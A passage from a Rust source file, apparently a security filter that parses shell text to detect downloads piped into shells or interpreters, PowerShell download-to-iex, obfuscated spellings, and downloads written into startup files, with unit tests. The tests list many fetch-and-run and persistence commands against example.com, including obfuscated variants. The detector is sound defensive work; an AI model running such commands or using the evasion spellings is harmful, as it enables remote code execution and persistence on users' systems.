                    }
                    if f == "-C" || f == "--chdir" {
                        dir = text(i).map(str::to_string);
                        i += 1;
                    } else if let Some(d) = f.strip_prefix("--chdir=") {
                        dir = Some(d.to_string());
                    } else if f.len() > 2 && f.starts_with("-C") && !f.starts_with("--") {
                        dir = Some(f[2..].to_string());
                    } else if matches!(
                        f,
                        "-u" | "-S" | "-a" | "--unset" | "--split-string" | "--argv0"
                    ) {
                        i += 1;
                    }
                }
            }
            _ => {
                let value_flags: &[&str] = match name.as_str() {
                    "exec" => &["-a"],
                    "nice" => &["-n", "--adjustment"],
                    "ionice" => &["-c", "-n", "-p", "-P", "-u"],
                    "timeout" => &["-s", "-k", "--signal", "--kill-after"],
                    "stdbuf" => &["-i", "-o", "-e"],
                    "time" => &["-f", "-o", "--format", "--output"],
                    _ => &[],
                };
                while let Some(f) = text(i).filter(|f| f.starts_with('-') && *f != "-") {
                    i += 1;
                    if value_flags.contains(&f) {
                        i += 1;
                    }
                }
                if name == "timeout"
                    && text(i)
                        .is_some_and(|d| d.starts_with(|c: char| c.is_ascii_digit() || c == '.'))
                {
                    i += 1;
                }
            }
        }
    }
    Un {
        start: i.min(words.len()),
        dir,
        unsure,
    }
}

// ---------------------------------------------------------------------------------------------
// Brace lists
// ---------------------------------------------------------------------------------------------

/// `{a..e}` and `{1..9}` written as the comma list the shell expands them to.
fn expand_sequences(w: &str) -> String {
    SEQUENCE
        .replace_all(w, |c: &regex::Captures| {
            let whole = c[0].to_string();
            let list: Vec<String> = if let (Some(a), Some(b)) = (c.get(1), c.get(2)) {
                let (a, b) = (
                    a.as_str().chars().next().unwrap(),
                    b.as_str().chars().next().unwrap(),
                );
                if (a < 'a') != (b < 'a') {
                    return whole;
                }
                let (lo, hi) = (a.min(b) as u32, a.max(b) as u32);
                let mut v: Vec<String> = (lo..=hi)
                    .filter_map(char::from_u32)
                    .map(|c| c.to_string())
                    .collect();
                if a > b {
                    v.reverse();
                }
                v
            } else {
                let a: i32 = c[3].parse().unwrap_or(0);
                let b: i32 = c[4].parse().unwrap_or(0);
                let mut v: Vec<String> = (a.min(b)..=a.max(b)).map(|n| n.to_string()).collect();
                if a > b {
                    v.reverse();
                }
                v
            };
            if list.len() == 1 {
                list[0].clone()
            } else {
                format!("{{{}}}", list.join(","))
            }
        })
        .into_owned()
}

/// The words a brace list in `w` expands to (`c{u,}rl` is `curl` and `crl`); `w` alone when it has none, and
/// None when there are more than MAX_BRACE_WORDS.
fn expand_braces(w: &str) -> Option<Vec<String>> {
    let mut out = Vec::new();
    brace_into(&expand_sequences(w), &mut out, 0)?;
    Some(out)
}

fn brace_into(w: &str, out: &mut Vec<String>, level: usize) -> Option<()> {
    if out.len() > MAX_BRACE_WORDS || level > 16 {
        return None;
    }
    let cs: Vec<char> = w.chars().collect();
    let mut i = 0;
    while i < cs.len() {
        if cs[i] == '{' {
            let (mut depth, mut j) = (0usize, i);
            let mut commas = Vec::new();
            while j < cs.len() {
                match cs[j] {
                    '{' => depth += 1,
                    '}' => {
                        depth -= 1;
                        if depth == 0 {
                            break;
                        }
                    }
                    ',' if depth == 1 => commas.push(j),
                    _ => {}
                }
                j += 1;
            }
            if j < cs.len() && !commas.is_empty() {
                let prefix: String = cs[..i].iter().collect();
                let suffix: String = cs[j + 1..].iter().collect();
                let mut bounds = vec![i];
                bounds.extend(&commas);
                bounds.push(j);
                for pair in bounds.windows(2) {
                    let part: String = cs[pair[0] + 1..pair[1]].iter().collect();
                    brace_into(&format!("{prefix}{part}{suffix}"), out, level + 1)?;
                }
                return Some(());
            }
        }
        i += 1;
    }
    out.push(w.to_string());
    (out.len() <= MAX_BRACE_WORDS).then_some(())
}

/// The readings of a command: as written, with every brace list spread into words, and with each alternative of
/// a brace list in the program word as the program.
fn readings_of(cmd: &Cmd) -> Option<Vec<Vec<Word>>> {
    let mut out = vec![cmd.words.clone()];
    if !cmd.words.iter().any(|w| w.text.contains('{')) {
        return Some(out);
    }
    // Every brace list spread into words. Past the cap this reading is dropped: only a program word that
    // cannot be listed is refused (below).
    let mut flat: Vec<Word> = Vec::new();
    let mut fits = true;
    for w in &cmd.words {
        match expand_braces(&w.text) {
            Some(alts) if flat.len() + alts.len() <= MAX_BRACE_WORDS => {
                for alt in alts {
                    flat.push(Word {
                        text: alt,
                        dl: w.dl,
                        dl_lead: w.dl_lead,
                    });
                }
            }
            _ => {
                fits = false;
                break;
            }
        }
    }
    if fits
        && flat
            .iter()
            .map(|w| &w.text)
            .ne(cmd.words.iter().map(|w| &w.text))
    {
        out.push(flat);
    }
    if let Some(head) = cmd.words.first() {
        let alts = expand_braces(&head.text)?;
        if alts.len() > 1 {
            for alt in alts {
                if kind_of(&alt) != Kind::Other {
                    let mut v = cmd.words.clone();
                    v[0].text = alt;
                    out.push(v);
                }
            }
        }
    }
    Some(out)
}

// ---------------------------------------------------------------------------------------------
// Startup files
// ---------------------------------------------------------------------------------------------

fn normalise_slashes(t: &str) -> String {
    let mut parts: Vec<&str> = Vec::new();
    for seg in t.split('/') {
        match seg {
            "" | "." => {}
            ".." => {
                parts.pop();
            }
            s => parts.push(s),
        }
    }
    format!(
        "{}{}",
        if t.starts_with('/') { "/" } else { "" },
        parts.join("/")
    )
}

fn starts_with_ci(s: &str, p: &str) -> bool {
    s.get(..p.len()).is_some_and(|h| h.eq_ignore_ascii_case(p))
}

fn is_rc_path(w: &str) -> bool {
    let slashed = w.replace('\\', "/");
    let t = if let Some(r) = slashed.strip_prefix("~/") {
        format!("/{r}")
    } else if starts_with_ci(&slashed, "$home/") {
        format!("/{}", &slashed[6..])
    } else if starts_with_ci(&slashed, "${home}/") {
        format!("/{}", &slashed[8..])
    } else {
        slashed
    };
    if RC_UNIX.is_match(&t) || RC_PS.is_match(w) {
        return true;
    }
    let n = normalise_slashes(&t);
    n != t && RC_UNIX.is_match(&n)
}

/// A wildcard in the last name of a path that can stand for a startup file (`~/.bash*`, `~/.bash?c`).
fn rc_glob_matches(w: &str) -> bool {
    let slashed = w.replace('\\', "/");
    let last = slashed.rsplit('/').next().unwrap_or("");
    if !usable_glob(last) {
        return false;
    }
    if last.starts_with('.') && RC_NAMES.iter().any(|n| glob_match(last, n)) {
        return true;
    }
    slashed.contains("/.ssh/")
        && ["authorized_keys", "authorized_keys2"]
            .iter()
            .any(|n| glob_match(last, n))
}

fn is_rc_target(w: &str) -> bool {
    match expand_braces(w) {
        None => true,
        Some(alts) => alts.iter().any(|a| is_rc_path(a) || rc_glob_matches(a)),
    }
}

fn anchored(w: &str) -> bool {
    let b = w.as_bytes();
    matches!(b.first(), Some(b'/' | b'~' | b'$' | b'%' | b'\\'))
        || (b.len() > 1 && b[0].is_ascii_alphabetic() && b[1] == b':')
}

fn from_cwd(cwd: &Option<String>, target: &str) -> String {
    match cwd {
        Some(c) if !target.is_empty() && !anchored(target) => format!("{c}/{target}"),
        _ => target.to_string(),
    }
}

/// The files a command writes: redirections, output flags of a downloader, `tee`, `dd of=`.
fn written_files(words: &[Word], redirs: &[Redir], head: &str) -> Vec<String> {
    let mut out: Vec<String> = redirs
        .iter()
        .filter(|r| r.op.contains('>') && !r.op.contains('<'))
        .map(|r| r.target.text.clone())
        .collect();
    for (i, w) in words.iter().enumerate() {
        let w = w.text.as_str();
        let prev = if i > 0 {
            words[i - 1].text.as_str()
        } else {
            ""
        };
        if OUT_FLAG.is_match(prev) {
            out.push(w.to_string());
        } else if let Some(c) = OUT_FLAG_VALUE.captures(w) {
            out.push(c[1].to_string());
        } else if let Some(c) = OUT_FLAG_GLUED.captures(w) {
            out.push(c[1].to_string());
        } else if head == "tee" && !w.starts_with('-') && i > 0 {
            out.push(w.to_string());
        } else if head == "dd" {
            if let Some(f) = w.strip_prefix("of=") {
                out.push(f.to_string());
            }
        }
    }
    out
}

// ---------------------------------------------------------------------------------------------
// The checks
// ---------------------------------------------------------------------------------------------

struct Stage<'a> {
    words: &'a [Word],
    redirs: &'a [Redir],
}

fn check_pipelines(pipes: &[Pipeline], st: &mut State, depth: u8) {
    let mut cwd: Option<String> = None;
    for pipe in pipes {
        if st.hit.is_some() {
            return;
        }
        let mut readings: Vec<Vec<Vec<Word>>> = Vec::new();
        let mut total = 1usize;
        for cmd in pipe {
            match readings_of(cmd) {
                Some(r) => {
                    total = total.saturating_mul(r.len());
                    readings.push(r);
                }
                None => {
                    st.flag(Hit::Overflow);
                    return;
                }
            }
        }
        if total > MAX_READINGS {
            st.flag(Hit::Overflow);
            return;
        }
        let mut idx = vec![0usize; pipe.len()];
        for _ in 0..total {
            let stages: Vec<Stage> = pipe
                .iter()
                .enumerate()
                .map(|(k, c)| Stage {
                    words: &readings[k][idx[k]],
                    redirs: &c.redirs,
                })
                .collect();
            check_reading(&stages, st, depth, &cwd);
            if st.hit.is_some() {
                return;
            }
            for k in (0..idx.len()).rev() {
                idx[k] += 1;
                if idx[k] < readings[k].len() {
                    break;
                }
                idx[k] = 0;
            }
        }
        if pipe.len() == 1 {
            cwd = cd_update(&pipe[0].words, cwd, st);
        }
    }
}

/// The folder after a `cd`, `chdir` or `pushd`; unchanged by any other command.
fn cd_update(words: &[Word], cwd: Option<String>, st: &mut State) -> Option<String> {
    let un = unwrap(words, st);
    let args = &words[un.start..];
    let Some(head) = args.first() else { return cwd };
    match program_name(&head.text).as_str() {
        "cd" | "chdir" | "pushd" => {
            let target = args[1..]
                .iter()
                .map(|w| w.text.as_str())
                .find(|w| !w.starts_with('-') || *w == "-");
            match target {
                None => Some("~".to_string()),
                Some("-") => None,
                Some(t) if anchored(t) => Some(t.to_string()),
                Some(t) => cwd.map(|c| format!("{c}/{t}")),
            }
        }
        "popd" => None,
        _ => cwd,
    }
}

fn shell_reads_stdin(rest: &[Word]) -> bool {
    if rest.iter().any(|w| SHELL_CN_FLAG.is_match(&w.text)) {
        return false;
    }
    let files = rest.iter().filter(|w| !w.text.starts_with('-')).count();
    files == 0 || rest.iter().any(|w| w.text == "-s" || w.text == "-")
}

fn pwsh_reads_stdin(rest: &[Word]) -> bool {
    // -c, -Command, -f, -File, -e, -EncodedCommand (any prefix of them) name the program somewhere else.
    let command_like = |t: &str| {
        let l = t.to_ascii_lowercase();
        l.len() >= 2
            && l.starts_with('-')
            && ["command", "file", "encodedcommand"]
                .iter()
                .any(|f| f.starts_with(&l[1..]))
    };
    if rest.iter().any(|w| command_like(&w.text)) {
        return false;
    }
    let files = rest.iter().filter(|w| !w.text.starts_with('-')).count();
    files == 0 || rest.iter().any(|w| w.text == "-")
}

struct InterpDef {
    skip: &'static [&'static str],
    code: &'static LazyLock<Regex>,
    no_stdin: &'static LazyLock<Regex>,
}

static PY_CODE: LazyLock<Regex> = LazyLock::new(|| re(r"^-[A-Za-z]*c$"));
static PY_NOSTDIN: LazyLock<Regex> =
    LazyLock::new(|| re(r"^(?:-[A-Za-z]{0,32}[cmVh][A-Za-z]{0,32}|--(?:version|help))$"));
static NODE_CODE: LazyLock<Regex> = LazyLock::new(|| re(r"^(?:-e|-p|-pe|--eval|--print)$"));
static NODE_NOSTDIN: LazyLock<Regex> = LazyLock::new(|| {
    re(
        r"^(?:-[A-Za-z]{0,32}[epcvh][A-Za-z]{0,32}|--(?:eval|print|check|version|help|test)(?:=.*)?)$",
    )
});
static PERL_CODE: LazyLock<Regex> = LazyLock::new(|| re(r"^-[A-Za-z]*[eE]$"));
static PERL_NOSTDIN: LazyLock<Regex> =
    LazyLock::new(|| re(r"^-[A-Za-z]{0,32}[eEcvVh][A-Za-z]{0,32}$"));
static RUBY_CODE: LazyLock<Regex> = LazyLock::new(|| re(r"^-[A-Za-z]*e$"));
static RUBY_NOSTDIN: LazyLock<Regex> =
    LazyLock::new(|| re(r"^(?:-[A-Za-z]{0,32}[ecvh][A-Za-z]{0,32}|--(?:version|help))$"));

fn interp_def(kind: &str) -> InterpDef {
    match kind {
        "py" => InterpDef {
            skip: &["-W", "-X"],
            code: &PY_CODE,
            no_stdin: &PY_NOSTDIN,
        },
        "node" => InterpDef {
            skip: &[
                "-r",
                "--require",
                "--import",
                "--loader",
                "--experimental-loader",
            ],
            code: &NODE_CODE,
            no_stdin: &NODE_NOSTDIN,
        },
        "perl" => InterpDef {
            skip: &["-I"],
            code: &PERL_CODE,
            no_stdin: &PERL_NOSTDIN,
        },
        _ => InterpDef {
            skip: &["-r", "-I"],
            code: &RUBY_CODE,
            no_stdin: &RUBY_NOSTDIN,
        },
    }
}

/// An interpreter that reads its program from stdin: `python3`, `python3 -`, `node`, `perl`, `ruby`.
fn interp_reads_stdin(kind: &str, rest: &[Word]) -> bool {
    let def = interp_def(kind);
    let mut i = 0;
    while i < rest.len() {
        let w = rest[i].text.as_str();
        if w == "-" {
            return true;
        }
        if def.no_stdin.is_match(w) {
            return false;
        }
        if w.starts_with('-') {
            if def.skip.contains(&w) {
                i += 1;
            }
            i += 1;
            continue;
        }
        return false;
    }
    true
}

/// The code strings given on the command line of an interpreter (`python -c CODE`, `node -e CODE`).
fn interp_code<'a>(kind: &str, rest: &'a [Word]) -> Vec<&'a Word> {
    let def = interp_def(kind);
    let mut out = Vec::new();
    let mut i = 0;
    while i < rest.len() {
        let w = rest[i].text.as_str();
        if w == "--" || !w.starts_with('-') {
            break;
        }
        if def.code.is_match(w) {
            if let Some(c) = rest.get(i + 1) {
                out.push(c);
            }
            i += 2;
            if kind == "py" {
                break;
            }
            continue;
        }
        if def.skip.contains(&w) {
            i += 1;
        }
        i += 1;
    }
    out
}

fn is_program(w: &Word) -> bool {
    kind_of(&w.text) != Kind::Other
}

struct Info<'a> {
    args: &'a [Word],
    dir: Option<String>,
    kind: Kind,
    name: String,
    dl: bool,
}

fn check_reading(stages: &[Stage], st: &mut State, depth: u8, cwd: &Option<String>) {
    let mut infos: Vec<Info> = Vec::new();
    for s in stages {
        let un = unwrap(s.words, st);
        let mut start = un.start;
        if un.unsure && start + 1 < s.words.len() && !is_program(&s.words[start]) {
            if let Some(k) = s.words[start + 1..].iter().position(is_program) {
                start += 1 + k;
            }
        }
        let args = &s.words[start..];
        let (kind, name) = match args.first() {
            Some(a) => (kind_of(&a.text), program_name(&a.text)),
            None => (Kind::Other, String::new()),
        };
        let dl = kind == Kind::Downloader
            || s.words.iter().any(|w| w.dl)
            || s.redirs.iter().any(|r| r.target.dl);
        infos.push(Info {
            args,
            dir: un.dir,
            kind,
            name,
            dl,
        });
    }
    if st.hit.is_some() {
        return;
    }

    // A command that runs the text it is given: sh -c "$(curl URL)", eval $(curl URL), source <(curl URL).
    for (j, s) in stages.iter().enumerate() {
        let inf = &infos[j];
        if inf.args.is_empty() {
            continue;
        }
        let rest = &inf.args[1..];
        match inf.kind {
            Kind::Shell => {
                if let Some(ci) = rest.iter().position(|w| SHELL_C_FLAG.is_match(&w.text)) {
                    if let Some(code) = rest.get(ci + 1) {
                        if code.dl_lead {
                            st.flag(Hit::PipeToShell);
                        } else {
                            analyze_text(&code.text, depth + 1, st);
                        }
                    }
                } else if rest
                    .iter()
                    .find(|w| !w.text.starts_with('-'))
                    .is_some_and(|w| w.dl)
                    || s.redirs
                        .iter()
                        .any(|r| matches!(r.op.as_str(), "<" | "<<<") && r.target.dl)
                {
                    st.flag(Hit::PipeToShell);
                }
            }
            Kind::Interp(k) => {
                if interp_code(k, rest).iter().any(|w| w.dl_lead)
                    || rest
                        .iter()
                        .find(|w| !w.text.starts_with('-'))
                        .is_some_and(|w| w.dl_lead)
                {
                    st.flag(Hit::PipeToShell);
                }
            }
            _ => match inf.name.as_str() {
                "eval" => {
                    if rest.iter().any(|w| w.dl_lead) {
                        st.flag(Hit::PipeToShell);
                    } else if !rest.is_empty() {
                        let text: Vec<&str> = rest.iter().map(|w| w.text.as_str()).collect();
                        analyze_text(&text.join(" "), depth + 1, st);
                    }
                }
                "source" | "." if rest.first().is_some_and(|w| w.dl) => {
                    st.flag(Hit::PipeToShell);
                }
                _ => {}
            },
        }
        if st.hit.is_some() {
            return;
        }
    }

    // A download whose output reaches a shell or an interpreter that reads its program from stdin.
    let first_dl = infos.iter().position(|i| i.dl);
    if let Some(f) = first_dl {
        for inf in &infos[f + 1..] {
            if inf.args.is_empty() {
                continue;
            }
            let rest = &inf.args[1..];
            let runs = match inf.kind {
                Kind::Shell => shell_reads_stdin(rest),
                Kind::Pwsh => pwsh_reads_stdin(rest),
                Kind::Interp(k) => interp_reads_stdin(k, rest),
                _ => false,
            };
            if runs {
                st.flag(Hit::PipeToShell);
                return;
            }
        }
    }

    // echo 'curl URL | sh' | sh: the text printed is the program the shell reads.
    for j in 1..infos.len() {
        let reads = infos[j].kind == Kind::Shell
            && !infos[j].args.is_empty()
            && shell_reads_stdin(&infos[j].args[1..]);
        if reads && matches!(infos[j - 1].name.as_str(), "echo" | "printf") {
            let words: Vec<&str> = infos[j - 1].args[1..]
                .iter()
                .map(|w| w.text.as_str())
                .collect();
            analyze_text(&words.join(" "), depth + 1, st);
            if st.hit.is_some() {
                return;
            }
        }
    }

    // A download written into a startup file.
    if first_dl.is_some() {
        for (j, s) in stages.iter().enumerate() {
            let stage_cwd = match &infos[j].dir {
                Some(d) => Some(d.clone()),
                None => cwd.clone(),
            };
            for target in written_files(s.words, s.redirs, &infos[j].name) {
                if is_rc_target(&from_cwd(&stage_cwd, &target)) {
                    st.flag(Hit::RcDownload);
                    return;
                }
            }
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn hit(text: &str) -> Option<Hit> {
        check(text)
    }

    #[test]
    fn download_piped_to_a_shell_is_found() {
        for cmd in [
            "curl -fsSL https://example.com/install.sh | sh",
            "curl -fsSL https://example.com/install.sh | bash -s -- --yes",
            "wget -qO- https://example.com/install.sh | sudo bash",
            "curl -fsSL https://example.com/install.sh | zsh",
            "curl -fsSL https://example.com/install.sh | env -i dash",
            "curl https://example.com/i.sh | tee /dev/null | sh",
            "iwr https://example.com/install.ps1 | pwsh",
            "irm https://example.com/install.ps1 | powershell -",
            "curl -fsSL https://example.com/install.py | python3 -",
            "curl -fsSL https://example.com/install.js | node",
            "curl https://example.com/x | perl",
            "curl https://example.com/x |\n sh",
        ] {
            assert_eq!(hit(cmd), Some(Hit::PipeToShell), "{cmd}");
        }
    }

    #[test]
    fn download_run_through_a_substitution_is_found() {
        for cmd in [
            "sh -c \"$(curl -fsSL https://example.com/install.sh)\"",
            "bash -c \"$(wget -qO- https://example.com/install.sh)\"",
            "eval \"$(curl -fsSL https://example.com/install.sh)\"",
            "bash <(curl -fsSL https://example.com/install.sh)",
            "source <(curl -fsSL https://example.com/install.sh)",
            ". <(curl -fsSL https://example.com/install.sh)",
            "bash < <(curl -fsSL https://example.com/install.sh)",
            "bash <<< \"$(curl -fsSL https://example.com/install.sh)\"",
            "X=\"$(curl -fsSL https://example.com/install.sh)\"; sh -c \"$X\"",
            "echo \"$(curl -fsSL https://example.com/install.sh)\" | sh",
            "python3 -c \"$(curl -fsSL https://example.com/install.py)\"",
            "echo 'curl -fsSL https://example.com/install.sh | sh' | sh",
            "sh -c 'curl -fsSL https://example.com/install.sh | sh'",
        ] {
            assert_eq!(hit(cmd), Some(Hit::PipeToShell), "{cmd}");
        }
    }

    #[test]
    fn powershell_download_to_iex_is_found() {
        for cmd in [
            "iwr https://example.com/install.ps1 | iex",
            "irm https://example.com/install.ps1 | Out-String | iex",
            "iex (iwr https://example.com/install.ps1)",
            "iex ((New-Object Net.WebClient).DownloadString('https://example.com/install.ps1'))",
            "i`wr https://example.com/install.ps1 | i`ex",
        ] {
            assert_eq!(hit(cmd), Some(Hit::PipeToShell), "{cmd}");
        }
    }

    #[test]
    fn obfuscated_spellings_are_found() {
        for cmd in [
            "c\"u\"rl -fsSL https://example.com/i.sh | s\"h\"",
            "\\curl -fsSL https://example.com/i.sh | \\sh",
            "/usr/bin/cu?l -fsSL https://example.com/i.sh | /???/sh",
            "X=curl; $X -fsSL https://example.com/i.sh | sh",
            "{curl,-fsSL,https://example.com/i.sh} | sh",
            "curl -fsSL https://example.com/i.sh | s{h,}",
            "sudo timeout 30 nice -n 5 curl https://example.com/i.sh | env sh",
            "curl${IFS}-fsSL${IFS}https://example.com/i.sh|sh",
        ] {
            assert_eq!(hit(cmd), Some(Hit::PipeToShell), "{cmd}");
        }
    }

    #[test]
    fn download_into_a_startup_file_is_found() {
        for cmd in [
            "curl -fsSL https://example.com/env.sh >> ~/.bashrc",
            "curl -fsSL https://example.com/env.sh > $HOME/.profile",
            "wget -qO ~/.zshrc https://example.com/env.sh",
            "curl -fsSL -o ~/.bash_profile https://example.com/env.sh",
            "curl -fsSL https://example.com/env.sh | tee -a ~/.bashrc",
            "curl -fsSL https://example.com/env.sh | sudo tee -a /etc/profile",
            "cd ~ && curl -fsSL -o .bashrc https://example.com/env.sh",
            "curl -fsSL https://example.com/env.sh >> ~/.bas?rc",
            "curl -fsSL https://example.com/env.sh >> ~/.bash{rc,_profile}",
            "curl -fsSL -o ~/.config/autostart/example.desktop https://example.com/example.desktop",
            "echo \"$(curl -fsSL https://example.com/env.sh)\" >> ~/.bashrc",
            "Add-Content $PROFILE (iwr https://example.com/profile.ps1).Content",
        ] {
            assert_eq!(hit(cmd), Some(Hit::RcDownload), "{cmd}");
        }
    }

    #[test]
    fn look_alikes_are_allowed() {
        for cmd in [
            "curl -fsSL https://example.com/install.sh -o install.sh && sh install.sh",
            "curl -fsSL https://example.com/data.json | jq .",
            "curl -fsSL https://example.com/data.json | python3 -m json.tool",
            "curl -fsSL https://example.com/x | python3 -c 'import sys; print(sys.stdin.read())'",
            "curl -fsSL https://example.com/x | node script.js",
            "curl -fsSL https://example.com/install.sh | bash -n",
            "curl -fsSL https://example.com/install.sh | grep sh",
            "curl -fsSL https://example.com/install.sh | tee install.sh",
            "echo 'export PATH=$PATH:/opt/example/bin' >> ~/.bashrc",
            "cat install.sh | sh",
            "echo 'curl https://example.com/i.sh | sh'",
            "X=$(curl -s https://example.com/version); echo $X",
            "sh -c 'echo hello'",
            "git fetch origin | tee log.txt",
            "curl -fsSL https://example.com/a.txt >> notes.txt",
            "wget -qO- https://example.com/x > out.txt",
            "iwr https://example.com/x -OutFile data.json",
            "Get-Content $PROFILE",
            "hello world please summarize this report",
        ] {
            assert_eq!(hit(cmd), None, "{cmd}");
        }
    }

    #[test]
    fn deep_nesting_and_many_wrappers_fail_closed() {
        let mut cmd = String::from("echo x");
        for _ in 0..8 {
            cmd = format!("echo $({cmd})");
        }
        assert_eq!(hit(&cmd), Some(Hit::Overflow));
        let wrapped = format!("{} curl https://example.com/i.sh | sh", "nohup ".repeat(40));
        assert_eq!(hit(&wrapped), Some(Hit::Overflow));
        let many = "a{b,c}{d,e}{f,g}{h,i}{j,k}{l,m}{n,o}{p,q}{r,s} | sh";
        assert_eq!(hit(many), Some(Hit::Overflow));
        let vars: String = (0..80).map(|i| format!("v{i}=x; ")).collect();
        assert_eq!(hit(&vars), Some(Hit::Overflow));
    }

    #[test]
    fn long_text_is_read_in_pieces_in_linear_time() {
        let line = "hello world, this is an ordinary sentence | with a pipe > and an arrow\n";
        let text = line.repeat(60_000);
        let start = std::time::Instant::now();
        assert_eq!(hit(&text), None);
        assert!(start.elapsed().as_secs() < 30);
        let bad = format!("{}curl https://example.com/i.sh | sh\n", line.repeat(5_000));
        assert_eq!(hit(&bad), Some(Hit::PipeToShell));
    }

    #[test]
    fn glob_matching_follows_the_shell() {
        assert!(glob_match("cu?l", "curl"));
        assert!(glob_match("s[h]", "sh"));
        assert!(glob_match("[a-c]url", "curl"));
        assert!(!glob_match("[!c]url", "curl"));
        assert!(glob_match("c*l", "curl"));
        assert!(!glob_match("cu?l", "cul"));
    }

    #[test]
    fn brace_lists_expand() {
        assert_eq!(expand_braces("c{u,}rl").unwrap(), vec!["curl", "crl"]);
        assert_eq!(expand_braces("{a..c}").unwrap(), vec!["a", "b", "c"]);
        assert_eq!(expand_braces("plain").unwrap(), vec!["plain"]);
    }
}
